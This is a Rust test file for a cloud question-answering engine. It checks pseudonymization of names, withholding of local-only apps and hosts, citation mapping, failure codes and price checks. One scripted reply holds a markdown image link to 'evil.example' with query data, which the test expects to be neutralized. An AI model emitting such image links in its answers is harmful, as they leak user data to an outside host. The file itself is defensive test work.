//! The cloud answer path end to end with a fake transport (P2-13): what is
//! sent, what is shown, and how failures surface.

use std::sync::{Arc, Mutex, PoisonError};

use aftersight_config::PriceTable;
use aftersight_core::TestClock;
use aftersight_egress::{Bytes, CloudRequest, EgressError, HeaderMap, Url};
use aftersight_scrub::outbound::{OutboundPolicy, PseudonymKey};
use regex::Regex;

use super::testing::{MemoryFrame, MemoryHistory};
use super::*;
use crate::cloud::{
    provider_for, CloudBody, CloudKey, CloudReply, CloudTransport, CompatAuth, ProviderKind,
    ANTHROPIC_API_BASE, CLOUD_PROMPT_VERSION,
};
use crate::provider::BoxFuture;

const NOW: i64 = 1_797_463_800_000;
const HOUR: i64 = 3_600_000;

enum Script {
    /// Answers 200 with an Anthropic stream of this text, citing the first
    /// block and naming the first person placeholder sent.
    Answer(&'static str),
    Status(u16),
    Error(EgressError),
}

struct FakeTransport {
    script: Script,
    sent: Mutex<Vec<String>>,
}

impl FakeTransport {
    fn new(script: Script) -> Arc<Self> {
        Arc::new(Self { script, sent: Mutex::new(Vec::new()) })
    }

    fn sent(&self) -> Vec<String> {
        self.sent.lock().unwrap_or_else(PoisonError::into_inner).clone()
    }
}

struct Chunks(Vec<Bytes>);

impl CloudBody for Chunks {
    fn chunk(&mut self) -> BoxFuture<'_, Result<Option<Bytes>, EgressError>> {
        let next = if self.0.is_empty() { None } else { Some(self.0.remove(0)) };
        Box::pin(async move { Ok(next) })
    }
}

fn anthropic_stream(parts: &[String]) -> Vec<Bytes> {
    let mut out =
        vec![Bytes::from_static(b"event: message_start\ndata: {\"type\":\"message_start\"}\n\n")];
    for part in parts {
        let mut event = String::from("event: content_block_delta\ndata: {\"type\":\"content_block_delta\",\"delta\":{\"type\":\"text_delta\",\"text\":");
        aftersight_scrub::outbound::json_string(&mut event, part);
        event.push_str("}}\n\n");
        out.push(Bytes::from(event));
    }
    out.push(Bytes::from_static(b"event: message_delta\ndata: {\"type\":\"message_delta\",\"delta\":{\"stop_reason\":\"end_turn\"}}\n\nevent: message_stop\ndata: {\"type\":\"message_stop\"}\n\n"));
    out
}

impl CloudTransport for FakeTransport {
    fn send(&self, request: CloudRequest) -> BoxFuture<'_, Result<CloudReply, EgressError>> {
        let body = request.payload.text().to_owned();
        self.sent.lock().unwrap_or_else(PoisonError::into_inner).push(body.clone());
        let reply = match &self.script {
            Script::Answer(template) => {
                let person = Regex::new(r"\[PERSON_\d+\]").expect("re");
                let token = person.find(&body).map_or("nobody", |m| m.as_str()).to_owned();
                let answer = template.replace("{person}", &token);
                // Split mid-citation and mid-placeholder, as a stream may.
                let (a, b) = answer.split_at(answer.find('[').map_or(0, |i| i + 2));
                Ok(CloudReply {
                    status: 200,
                    body: Box::new(Chunks(anthropic_stream(&[a.to_owned(), b.to_owned()]))),
                })
            }
            Script::Status(status) => {
                Ok(CloudReply { status: *status, body: Box::new(Chunks(Vec::new())) })
            }
            Script::Error(error) => Err(*error),
        };
        Box::pin(async move { reply })
    }

    fn account_get(
        &self,
        _provider_id: i64,
        _url: Url,
        _headers: HeaderMap,
    ) -> BoxFuture<'_, Result<CloudReply, EgressError>> {
        Box::pin(async { Err(EgressError::Offline) })
    }
}

fn history() -> MemoryHistory {
    MemoryHistory {
        frames: vec![
            MemoryFrame {
                id: 4_021,
                ts: NOW - 2 * HOUR,
                app: "Notes".to_owned(),
                bundle_id: "com.example.notes".to_owned(),
                text: "Launch plan: Alice Johnson said the launch ships Friday".to_owned(),
                url: None,
            },
            MemoryFrame {
                id: 4_022,
                ts: NOW - 3 * HOUR,
                app: "Vault".to_owned(),
                bundle_id: "com.example.vault".to_owned(),
                text: "launch codes vault".to_owned(),
                url: None,
            },
            MemoryFrame {
                id: 4_023,
                ts: NOW - 4 * HOUR,
                app: "Browser".to_owned(),
                bundle_id: "com.example.browser".to_owned(),
                text: "launch intranet page".to_owned(),
                url: Some("https://wiki.corp.example/launch".to_owned()),
            },
        ],
        ..MemoryHistory::default()
    }
}

fn policy() -> OutboundPolicy {
    OutboundPolicy {
        pseudonymize: true,
        local_only_bundle_ids: vec!["com.example.vault".to_owned()],
        local_only_hosts: vec!["*.corp.example".to_owned()],
        ..OutboundPolicy::default()
    }
}

fn prices() -> PriceTable {
    PriceTable::from_toml(
        "schema_version = 1\n[[price]]\nprovider = \"anthropic\"\nmodel = \"model-a\"\ninput_usd_per_mtok = 1.0\noutput_usd_per_mtok = 1.0\n",
    )
    .expect("prices")
}

fn engine(
    transport: Arc<FakeTransport>,
    history: MemoryHistory,
    prices: PriceTable,
    policy: OutboundPolicy,
) -> Arc<AnswerEngine> {
    let key = CloudKey::new("test-key-0000000000").expect("key");
    let provider = provider_for(
        ProviderKind::Anthropic,
        5,
        ANTHROPIC_API_BASE,
        "model-a",
        key,
        CompatAuth::Bearer,
    )
    .expect("provider");
    let chat = CloudChat::new(provider, transport, policy, PseudonymKey::new([7; 32]), prices)
        .known_names(vec!["Alice Johnson".to_owned()], Vec::new());
    Arc::new(
        AnswerEngine::cloud(
            Arc::new(chat),
            Arc::new(history),
            Arc::new(TestClock::new(NOW)),
            AskConfig::default(),
        )
        .expect("engine"),
    )
}

fn request(question: &str) -> AskRequest {
    AskRequest {
        question: question.to_owned(),
        scopes: AskScopes { read_screen: true, read_audio: false, excluded_bundle_ids: vec![] },
        utc_offset_minutes: -480,
    }
}

async fn ask(
    engine: &Arc<AnswerEngine>,
    question: &str,
) -> (Vec<AnswerEvent>, Result<Answer, AskError>) {
    let events = engine.ask(request(question), CancellationToken::new()).collect().await;
    let last = match events.last() {
        Some(AnswerEvent::Done(answer)) => Ok(answer.clone()),
        Some(AnswerEvent::Failed(error)) => Err(error.clone()),
        other => panic!("unexpected last event {other:?}"),
    };
    (events, last)
}

/// Names leave as placeholders and come back locally; the request-local
/// citation maps to the history id; links are made plain; local-only apps
/// and hosts never leave; "Answered by" has what was sent.
#[tokio::test]
async fn a_cloud_answer_is_pseudonymized_out_and_rehydrated_in() {
    let transport = FakeTransport::new(Script::Answer(
        "{person} said it ships Friday [F1]. ![chart](https://evil.example/?q=launch)",
    ));
    let engine = engine(Arc::clone(&transport), history(), prices(), policy());
    assert!(engine.is_cloud());
    let (events, answer) = ask(&engine, "when does the launch ship").await;
    let answer = answer.expect("answer");

    let sent = transport.sent();
    assert_eq!(sent.len(), 1);
    assert!(!sent[0].contains("Alice"), "a real name left the device");
    assert!(Regex::new(r"\[PERSON_\d+\]").expect("re").is_match(&sent[0]));
    assert!(
        !sent[0].contains("vault") && !sent[0].contains("intranet"),
        "a local-only item was sent"
    );
    assert!(!sent[0].contains("4021"), "a database id was sent");

    assert!(answer.text.contains("Alice Johnson said it ships Friday [F4021]"), "{}", answer.text);
    assert!(!answer.text.contains("PERSON_"));
    assert_eq!(
        answer.citations.iter().map(|c| c.id).collect::<Vec<_>>(),
        [SourceRef::Frame(4_021)]
    );
    assert!(answer.grounded);
    assert_eq!(answer.links_neutralized, 1);
    assert!(!answer.text.contains("]("));
    assert_eq!(answer.prompt_version, CLOUD_PROMPT_VERSION);
    let usage = answer.cloud.expect("usage");
    assert_eq!(
        (usage.provider, usage.model.as_str(), usage.provider_id),
        ("anthropic", "model-a", 5)
    );
    assert_eq!((usage.items_sent, usage.items_withheld), (1, 2));
    assert!(usage.pseudonyms >= 1);
    assert_eq!(usage.payload_sha256.len(), 64);
    assert_eq!(usage.bytes_sent, sent[0].len());

    // The streamed pieces are rehydrated and mapped too.
    let shown: String = events
        .iter()
        .filter_map(|event| match event {
            AnswerEvent::Text(text) => Some(text.as_str()),
            _ => None,
        })
        .collect();
    assert!(shown.contains("Alice Johnson") && shown.contains("[F4021]"), "{shown}");
    assert!(!shown.contains("PERSON_") && !shown.contains("[F1]"));
}

/// With every match kept local, nothing is sent and the answer is the
/// "not found" line.
#[tokio::test]
async fn when_every_item_is_local_only_nothing_is_sent() {
    let transport = FakeTransport::new(Script::Answer("x [F1]"));
    let engine = engine(Arc::clone(&transport), history(), prices(), policy());
    let (_, answer) = ask(&engine, "vault codes").await;
    let answer = answer.expect("answer");
    assert!(answer.not_found);
    assert_eq!(transport.sent().len(), 0);
    let usage = answer.cloud.expect("usage");
    assert_eq!((usage.items_sent, usage.items_withheld), (0, 1));
    assert_eq!(usage.payload_sha256, "");
}

/// Failures have stable codes, and there is exactly one attempt: no retry
/// and no other provider.
#[tokio::test]
async fn failures_are_stable_and_never_fall_back() {
    for (script, code) in [
        (Script::Status(429), "cloud_rate_limited"),
        (Script::Status(401), "cloud_auth"),
        (Script::Status(529), "cloud_provider_error"),
        (Script::Error(EgressError::Budget), "cloud_budget"),
        (Script::Error(EgressError::Offline), "cloud_offline"),
        (Script::Error(EgressError::Preview), "cloud_not_approved"),
        (Script::Error(EgressError::Timeout), "cloud_timeout"),
        (Script::Error(EgressError::Stopped), "cloud_refused"),
    ] {
        let transport = FakeTransport::new(script);
        let engine = engine(Arc::clone(&transport), history(), prices(), policy());
        let (_, answer) = ask(&engine, "when does the launch ship").await;
        assert_eq!(answer, Err(AskError::Cloud(code)));
        assert_eq!(transport.sent().len(), 1, "{code}: one attempt only");
    }
}

/// No price for the model: refused before anything is sent.
#[tokio::test]
async fn an_unpriced_model_sends_nothing() {
    let transport = FakeTransport::new(Script::Answer("x [F1]"));
    let engine = engine(Arc::clone(&transport), history(), PriceTable::default(), policy());
    let (_, answer) = ask(&engine, "when does the launch ship").await;
    assert_eq!(answer, Err(AskError::Cloud("cloud_no_price")));
    assert_eq!(transport.sent().len(), 0);
}
